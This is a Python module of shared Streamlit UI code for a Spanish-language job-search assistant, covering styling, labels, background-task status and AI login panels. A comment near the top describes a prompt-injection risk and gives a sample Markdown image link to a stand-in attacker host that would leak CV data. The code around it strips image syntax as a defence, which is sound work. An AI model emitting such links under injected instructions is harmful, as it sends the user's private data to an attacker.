"""Piezas compartidas de la UI de Streamlit."""
from __future__ import annotations

import os
import re
import threading
import time
from datetime import datetime, timezone
from pathlib import Path

import streamlit as st

from . import config, llm, usage
from .llm import LLMAuthError
from .services import Lazarus, run_id_of


# --------------------------------------------------------------- SEC-001: Markdown seguro
# El asistente de IA procesa texto no confiable (descripciones de vacantes, páginas web). Si una
# inyección de prompt lograra que emitiera ![x](https://atacante/?d=DATOS), st.markdown cargaría
# esa imagen y filtraría datos del CV sin un clic. safe_md() quita el '!' que convierte un enlace
# en imagen; el texto, las listas y los enlaces http(s) quedan intactos. El HTML crudo no se
# renderiza salvo unsafe_allow_html=True, que solo usamos con texto propio (CSS, chips escapados).
_IMG_MD = re.compile(r"!(?=\[)")


def safe_md(text):
    """Neutraliza imágenes Markdown en cualquier texto que se dibuje. Deja pasar lo no-string."""
    if not isinstance(text, str):
        return text
    return _IMG_MD.sub("", text)


_MD_HARDENED = False


def harden_markdown() -> None:
    """Un único punto de control para SEC-001: pasa por safe_md todo lo que se renderice con
    st.markdown / info / success / warning / error / caption / write. Así ningún sink de salida
    del modelo queda sin filtrar, incluidos los que se agreguen más adelante."""
    global _MD_HARDENED
    if _MD_HARDENED:
        return
    for _name in ("markdown", "info", "success", "warning", "error", "caption"):
        _orig = getattr(st, _name)

        def _wrap(orig):
            def inner(body="", *args, **kwargs):
                return orig(safe_md(body), *args, **kwargs)
            return inner

        setattr(st, _name, _wrap(_orig))

    _write = st.write

    def _safe_write(*args, **kwargs):
        return _write(*(safe_md(a) for a in args), **kwargs)

    st.write = _safe_write
    _MD_HARDENED = True


harden_markdown()


# Nombres para el usuario: sin términos técnicos ni nombres de proveedores donde no hacen falta.
SERVICE_LABELS = {"brightdata": "LinkedIn, Indeed y Glassdoor", "firecrawl": "Portales de empleo"}
SENIORITY = {"intern": "Practicante", "junior": "Junior", "mid": "Semi senior", "senior": "Senior",
             "lead": "Líder", "unknown": "Sin dato", None: "Sin dato"}
# Nivel con años de experiencia, para quien no conoce los términos de la industria.
LEVEL_LABELS = {"intern": "Practicante · sin experiencia", "junior": "Junior · 0 a 2 años",
                "mid": "Semi senior · 2 a 5 años", "senior": "Senior · 5 a 8 años",
                "lead": "Líder · más de 8 años", "unknown": "Sin dato", None: "Sin dato"}
TRACK_LABELS = {"favorito": "Favorita", "aplicado": "Me postulé", "no_me_gusta": "No me gusta", "no_mostrar": "Oculta"}
TRACK_ICONS = {"favorito": ":material/star:", "aplicado": ":material/send:", "no_me_gusta": ":material/thumb_down:",
               "no_mostrar": ":material/visibility_off:"}

# ------------------------------------------------------------- sistema de diseño
# Una sola paleta, una escala tipográfica y los mismos componentes en todas las páginas.
BRAND = "#C2582B"
CHART_COLORS = ["#C2582B", "#E8A07A", "#7A3214", "#F4CDB3", "#8C8C8C", "#4A4A4A"]
OK, BAD = "#2E7D4F", "#C62828"

_CSS = """
<style>
.lz-head { margin: -0.5rem 0 1.4rem 0; }
.lz-head p.lz-eyebrow { color: #C2582B; font-size: .74rem !important; font-weight: 700 !important; letter-spacing: .09em;
              text-transform: uppercase; margin: 0 0 .35rem 0 !important; line-height: 1.2 !important; }
.lz-head p.lz-title { font-size: 2.05rem !important; font-weight: 750 !important; line-height: 1.15 !important;
              margin: 0 !important; letter-spacing: -.015em; }
.lz-head p.lz-sub { opacity: .68; font-size: 1rem !important; line-height: 1.5 !important; margin: .5rem 0 0 0 !important;
              max-width: 52rem; }
/* Títulos de sección: un solo tamaño en toda la app */
[data-testid="stMain"] h3 { font-size: 1.12rem !important; font-weight: 700 !important; padding: .9rem 0 .15rem 0 !important; }
[data-testid="stMain"] h4 { font-size: 1rem !important; font-weight: 700 !important; padding: .2rem 0 0 0 !important; }
/* Tarjetas: mismo radio en todo */
[data-testid="stVerticalBlockBorderWrapper"], [data-testid="stExpander"] details { border-radius: .75rem !important; }
/* Tarjeta de marca */
.st-key-hero, [class*="st-key-brand"] { background: rgba(194, 88, 43, .08); border: 1px solid rgba(194, 88, 43, .38);
    border-radius: .75rem; padding: 1.3rem 1.5rem; }
[class*="st-key-step_"] { border-top: 3px solid #C2582B !important; }
p.kicker { color: #C2582B; font-size: .74rem; font-weight: 700; letter-spacing: .09em; text-transform: uppercase; margin: .6rem 0 .2rem 0; }
[data-testid="stMain"] [data-testid="stMarkdownContainer"] a { color: #C2582B; text-decoration-color: rgba(194, 88, 43, .4); }
/* Indicadores */
.lz-stat { padding-bottom: .3rem; }
p.lz-stat-label { font-size: .8rem !important; opacity: .65; margin: 0 !important; line-height: 1.3 !important; }
p.lz-stat-value { font-size: 1.5rem !important; font-weight: 700 !important; line-height: 1.25 !important; margin: .15rem 0 0 0 !important; }
p.lz-stat-sub { font-size: .8rem !important; opacity: .65; margin: .1rem 0 0 0 !important; line-height: 1.3 !important; }
</style>
"""


def header(title: str, subtitle: str | None = None, eyebrow: str | None = None) -> None:
    """Encabezado igual en todas las páginas: grupo, título y una línea que explica la página."""
    import html
    parts = ['<div class="lz-head">']
    if eyebrow:
        parts.append(f'<p class="lz-eyebrow">{html.escape(eyebrow)}</p>')
    parts.append(f'<p class="lz-title">{html.escape(title)}</p>')
    if subtitle:
        parts.append(f'<p class="lz-sub">{html.escape(subtitle)}</p>')
    st.markdown("".join(parts) + "</div>", unsafe_allow_html=True)


def section(title: str, icon: str | None = None, caption: str | None = None) -> None:
    st.markdown(f"### {f':material/{icon}: ' if icon else ''}{title}")
    if caption:
        st.caption(caption)


def chips(items, color: str = "orange", empty: str = "—") -> str:
    """Lista de etiquetas con el estilo de la marca (para st.markdown)."""
    items = [str(x).replace("[", "(").replace("]", ")") for x in (items or []) if str(x).strip()]
    return " ".join(f":{color}-badge[{x}]" for x in items) if items else empty


def stats(items: list[tuple]) -> None:
    """Fila de indicadores en tarjetas: (etiqueta, valor) o (etiqueta, valor, detalle)."""
    import html
    cols = st.columns(len(items))
    for col, item in zip(cols, items):
        label, value, sub = (list(item) + [None])[:3]
        with col.container(border=True, height="stretch"):
            st.markdown(f'<div class="lz-stat"><p class="lz-stat-label">{html.escape(str(label))}</p>'
                        f'<p class="lz-stat-value">{html.escape(str(value))}</p>'
                        + (f'<p class="lz-stat-sub">{html.escape(str(sub))}</p>' if sub else "") + "</div>",
                        unsafe_allow_html=True)


def actions(align: str = "left"):
    """Fila de botones, uno al lado del otro."""
    return st.container(horizontal=True, horizontal_alignment=align, gap="small", vertical_alignment="center")


def brand_chart(chart):
    """Aplica la tipografía y los colores de la marca a un gráfico de Altair."""
    return (chart.configure(font="Manrope").configure_range(category=CHART_COLORS)
            .configure_axis(grid=False, labelFontSize=12, titleFontSize=12, titleFontWeight=500)
            .configure_view(strokeWidth=0).configure_legend(orient="top", title=None, labelFontSize=12, offset=4))


def open_folder(path) -> bool:
    """Abre una carpeta en el Explorador de Windows. Devuelve False en otros sistemas."""
    Path(path).mkdir(parents=True, exist_ok=True)
    if os.name == "nt":
        os.startfile(str(path))  # noqa: S606 - carpeta local del usuario
        return True
    return False


def tracking_buttons(app: Lazarus, job_id: int, current: str | None, key: str) -> None:
    """Botones para marcar una posición: favorita, me postulé, no me gusta, ocultar."""
    row = actions()
    for status in ("favorito", "aplicado", "no_me_gusta", "no_mostrar"):
        active = current == status
        if row.button(TRACK_LABELS[status], icon=TRACK_ICONS[status], key=f"tr_{status}_{key}",
                      type="primary" if active else "secondary",
                      help="Toca otra vez para quitar la marca" if active else None):
            res = app.set_status(job_id, None if active else status)
            if res.get("files"):
                st.session_state[f"saved_{job_id}"] = res["files"]
            st.rerun()


FRESHNESS = {None: "Cualquier fecha", "day": "Últimas 24 horas", "3days": "Últimos 3 días",
             "week": "Última semana", "month": "Último mes"}


def age_label(posted_on: str | None) -> str:
    """'hoy', 'ayer', 'hace 5 días'… desde una fecha AAAA-MM-DD."""
    if not posted_on:
        return "Sin fecha"
    from datetime import date
    try:
        days = (date.today() - date.fromisoformat(posted_on)).days
    except ValueError:
        return "Sin fecha"
    return "Hoy" if days <= 0 else "Ayer" if days == 1 else f"Hace {days} días" if days < 31 else f"Hace {days // 30} meses"


EMPLOYMENT = {"full_time": "Tiempo completo", "part_time": "Part time", "contract": "Por proyecto",
              "internship": "Pasantía", "unknown": "Sin dato", None: "Sin dato"}
MODALITY = {"remote": "Remoto", "hybrid": "Híbrido", "onsite": "Presencial", "unknown": "Sin dato", None: "Sin dato"}
RUN_KINDS = {"search": "Búsqueda", "analyze": "Revisión de vacantes", "explain": "Explicaciones",
             "cv_profile_edit": "Corrección del perfil del CV",
             "cv_recalculate": "Recálculo de afinidad", "resume_source": "Recuperación de resultados",
             "cover_letter": "Carta", "cv_upload": "Carga de CV", "cv_activate": "Cambio de CV",
             "settings": "Configuración", "key_test": "Prueba de conexión",
             "company_research": "Investigación de empresa", "tailor_cv": "CV a medida",
             "job_from_url": "Posición desde un link", "interview_prep": "Guía de entrevista",
             "interview_feedback": "Práctica de entrevista", "verify_open": "Verificar posición",
             "tracking": "Seguimiento", "interview_stage": "Preparación de etapa",
             "learning_plan": "Plan de estudio", "tutor_chat": "Chat con el tutor"}
RUN_STATUS = {"ok": "Correcta", "error": "Con error", "running": "En curso"}


@st.cache_resource
def get_app() -> Lazarus:
    from .worker import Worker

    app = Lazarus(config.load())
    app.worker = Worker(app)
    app.worker.resume_pending()  # retoma ofertas sin revisar de sesiones anteriores
    return app


ASSETS = Path(__file__).parent / "assets"
ICON = str(ASSETS / "icon.png")


# Grupo del menú de cada página (se muestra arriba del título).
GROUPS = {"Mi CV": "Tu búsqueda", "Buscar empleo": "Tu búsqueda", "Vacantes recomendadas": "Tu búsqueda",
          "Mis postulaciones": "Tu búsqueda", "Carta de presentación": "Prepárate", "Preparar entrevista": "Prepárate",
          "Qué pide el mercado": "Prepárate", "Tutor Lazarus": "Prepárate", "Configuración": "Ajustes",
          "Actividad y diagnóstico": "Ajustes"}


def page(title: str, subtitle: str | None = None, show_title: bool = True) -> Lazarus:
    st.set_page_config(page_title=f"Lazarus · {title}", page_icon=ICON, layout="wide")
    st.logo(ICON, icon_image=ICON, size="large")
    st.markdown(_CSS, unsafe_allow_html=True)
    app = get_app()
    sidebar(app)
    if show_title:
        header(title, subtitle, GROUPS.get(title))
    return app


def sidebar(app: Lazarus) -> None:
    with st.sidebar:
        cv = app.active_cv()
        st.caption("CV activo")
        st.write(cv["filename"] if cv else "Sin CV")
        st.caption("Uso del plan este mes")
        for service, label in SERVICE_LABELS.items():
            s = usage.status(app.db, app.cfg)[service]
            st.progress(min(s["ratio"], 1.0), text=f"{label}: {s['ratio']:.0%}")
            if s["blocked"]:
                st.error(f"{label}: se agotó el plan del mes.")
            elif s["warn"]:
                st.warning(f"{label}: queda poco plan este mes.")
        if app.log.debug:
            st.warning("Diagnóstico detallado activo. Desactívalo en Configuración al terminar.")
        work_status(app)
        auth = st.session_state.get("llm_auth")
        if auth is None and llm.resolve_binary(app.cfg):
            auth = st.session_state["llm_auth"] = llm.auth_status(app.cfg)
        if st.session_state.get("llm_login") or (auth and not auth["logged_in"]):
            st.divider()
            ai_panel(app, key="sidebar")
        if os.getenv("LAZARUS_LAUNCHER") == "1":
            st.divider()
            if st.button("Cerrar Lazarus", use_container_width=True):
                st.info("Lazarus se cerró. Ya puedes cerrar esta pestaña.")
                threading.Timer(1.0, shutdown_lazarus).start()
                st.stop()


@st.fragment(run_every=3)
def work_status(app: Lazarus) -> None:
    """Estado del trabajo en segundo plano. Se actualiza solo cada 3 segundos."""
    worker = getattr(app, "worker", None)
    if not worker:
        return
    for t in worker.active():
        st.divider()
        st.caption("Trabajando en segundo plano")
        label = t.params.get("keyword") or t.params.get("label") or f"búsqueda {t.search_id}"
        if t.total:
            st.progress(t.done / t.total, text=f"{t.stage} ({label}): {t.done} de {t.total}")
        else:
            st.progress(0.0, text=f"{t.stage} ({label})...")
    recent = [t for t in worker.tasks.values() if t.status == "error" and t.finished and time.time() - t.finished < 600]
    for t in recent[-1:]:
        st.error(f"{t.stage}: {(t.error or '')[:300]}" + (f"\n\nCódigo de referencia: {t.run_id[:8]}" if t.run_id else ""))
        if t.auth_error:
            st.session_state["llm_auth"] = {"supported": True, "logged_in": False, "email": None}


@st.fragment(run_every=1.2)
def _busy_indicator(app: Lazarus, key: str, busy_text: str) -> None:
    """Indicador en vivo mientras una tarea corre: spinner animado + tiempo transcurrido. Se refresca
    solo cada ~1s; cuando la tarea termina, refresca la página para mostrar el resultado."""
    t = app.worker.latest_for_key(key)
    if not t or not t.active:
        st.rerun(scope="app")
        return
    elapsed = int(time.time() - t.created)
    mins, secs = divmod(elapsed, 60)
    tiempo = f"{mins}m {secs:02d}s" if mins else f"{secs}s"
    with st.status(f"{busy_text}… · trabajando hace {tiempo}", state="running"):
        st.caption("Podés seguir usando Lazarus; esto se actualiza solo al terminar.")


def task_box(app: Lazarus, key: str, busy_text: str) -> str | None:
    """Muestra el estado de una tarea en segundo plano. Devuelve "busy", "error", "done" o None."""
    t = app.worker.latest_for_key(key)
    if not t:
        return None
    if t.active:
        _busy_indicator(app, key, busy_text)
        return "busy"
    if t.status == "error":
        st.error(f"No se pudo completar: {t.error}" + (f" (código de referencia {t.run_id[:8]})" if t.run_id else ""))
        if t.auth_error:
            st.session_state["llm_auth"] = {"supported": True, "logged_in": False, "email": None}
        return "error"
    return "done"


@st.fragment(run_every=3)
def watch_tasks(app: Lazarus, keys: list[str]) -> None:
    """Actualiza la página cuando termina una tarea en segundo plano de esta página."""
    busy = {k for k in keys if (t := app.worker.latest_for_key(k)) and t.active}
    prev = st.session_state.get("_watch_busy", set())
    st.session_state["_watch_busy"] = busy
    if prev - busy:
        st.rerun(scope="app")


def shutdown_lazarus() -> None:
    """Cierra Lazarus y TODO su árbol de procesos (incluye logins de Claude/Codex en segundo plano)
    para no dejar procesos huérfanos de Python que luego impidan actualizar o reinstalar."""
    pid = os.getpid()
    if os.name == "nt":
        try:
            import subprocess
            subprocess.run(["taskkill", "/F", "/T", "/PID", str(pid)], capture_output=True,
                           creationflags=0x08000000)
        except Exception:  # noqa: BLE001
            pass
    os._exit(0)


def local_time(iso: str | None, fmt: str = "%d/%m %H:%M") -> str:
    """Convierte un timestamp ISO (guardado en UTC) a la hora local del equipo, para mostrar."""
    if not iso:
        return ""
    try:
        dt = datetime.fromisoformat(iso)
    except (ValueError, TypeError):
        return str(iso)[:16]
    if dt.tzinfo is None:
        dt = dt.replace(tzinfo=timezone.utc)
    return dt.astimezone().strftime(fmt)


def render_research(r: dict) -> None:
    st.markdown(f"#### :material/apartment: Sobre la empresa")
    st.caption(f"Investigado el {local_time(r.get('created_at'), '%d/%m/%Y')}")
    if r.get("ambiguity"):
        st.warning(r["ambiguity"])
    st.write(r.get("summary", ""))
    rows = [("Qué hace", r.get("what_they_do")), ("Tamaño y ubicaciones", r.get("size_and_locations")),
            ("Cultura y opiniones de empleados", r.get("culture_and_reviews"))]
    for label, text in rows:
        if text:
            st.markdown(f"**{label}:** {text}")
    for label, items in (("Productos y tecnología", r.get("products_and_tech")), ("Noticias recientes", r.get("recent_news")),
                         ("Señales de alerta", r.get("red_flags")), ("Preguntas para la entrevista", r.get("questions_to_ask"))):
        if items:
            st.markdown(f"**{label}**\n" + "\n".join(f"- {x}" for x in items))
    if r.get("sources"):
        st.caption("Fuentes: " + " · ".join(f"[{s['title'] or s['url']}]({s['url']})" for s in r["sources"][:8]))


def ai_panel(app: Lazarus, key: str = "main") -> bool:
    """Estado de la sesión del asistente activo (Claude o ChatGPT/Codex) con botón para iniciar
    sesión. Devuelve True si hay sesión. Se adapta al proveedor elegido en Configuración."""
    cfg = app.cfg
    m = llm.meta(cfg)
    prov_label = m["label"]
    short = prov_label.split(" (")[0]  # "Claude" o "ChatGPT"
    login = st.session_state.get("llm_login")
    if login and not login.done:
        st.info(f"Se abrió el navegador. Inicia sesión con {m['account']} y aprueba el acceso. "
                "Después vuelve a esta pestaña.")
        for url in login.urls()[:1]:
            st.link_button("Si el navegador no se abrió, haz clic aquí", url)
        row = actions()
        if row.button("Ya aprobé el acceso", key=f"done_{key}", type="primary"):
            st.rerun()
        if row.button("Cancelar", key=f"cancel_{key}"):
            login.cancel()
            st.session_state.pop("llm_login", None)
            st.rerun()
        return False
    if login and login.done:
        st.session_state.pop("llm_login", None)
        st.session_state.pop("llm_auth", None)
        if login.returncode != 0:
            st.error("No se completó el inicio de sesión. " + " ".join(login.lines[-3:]))

    status = st.session_state.get("llm_auth") or llm.auth_status(cfg)
    st.session_state["llm_auth"] = status
    if status["logged_in"]:
        who = f" como {status['email']}" if status.get("email") else ""
        st.success(f"Sesión de {prov_label} iniciada{who}.", icon=":material/check_circle:")
        row = actions()
        test = row.button("Probar conexión", key=f"test_{key}", icon=":material/network_check:")
        if row.button("Iniciar sesión de nuevo", key=f"relogin_{key}", icon=":material/login:"):
            _start_login(app)
        if test:
            with st.spinner("Probando..."):
                r = llm.test_call(cfg)
            (st.success if r["ok"] else st.error)(r["message"])
            if not r["ok"] and any(w in r["message"].lower() for w in ("auth", "sesión", "login")):
                st.session_state["llm_auth"] = {**status, "logged_in": False}
        return True
    st.warning(f"No hay una sesión activa de {prov_label}.", icon=":material/key_off:")
    if not status.get("supported", True):
        st.caption(status.get("detail", ""))
    if st.button(f"Iniciar sesión en {short}", key=f"login_{key}", type="primary"):
        _start_login(app)
    return False


# Alias histórico: las vistas importan `claude_panel`.
claude_panel = ai_panel


def _start_login(app: Lazarus) -> None:
    try:
        st.session_state["llm_login"] = llm.start_login(app.cfg)
        st.session_state.pop("llm_auth", None)
        st.rerun()
    except Exception as exc:  # noqa: BLE001
        st.error(f"No pude iniciar el inicio de sesión: {exc}")


def show_error(exc: BaseException, what: str) -> None:
    rid = run_id_of(exc)
    if isinstance(exc, LLMAuthError) or isinstance(exc.__cause__, LLMAuthError):
        app = get_app()
        st.error(f"**{what}** — la sesión de {llm.label(app.cfg)} venció.")
        st.session_state["llm_auth"] = {"supported": True, "logged_in": False, "email": None}
        ai_panel(app, key="error")
        return
    msg = f"**{what}** — {exc}"
    if rid:
        msg += f"\n\nCódigo de referencia: `{rid[:8]}`. El detalle está en **Actividad y diagnóstico**."
        st.session_state["selected_run"] = rid
    st.error(msg)


def run_note(run_id: str | None) -> None:
    if run_id:
        st.caption(f"Código de referencia: `{run_id[:8]}`")
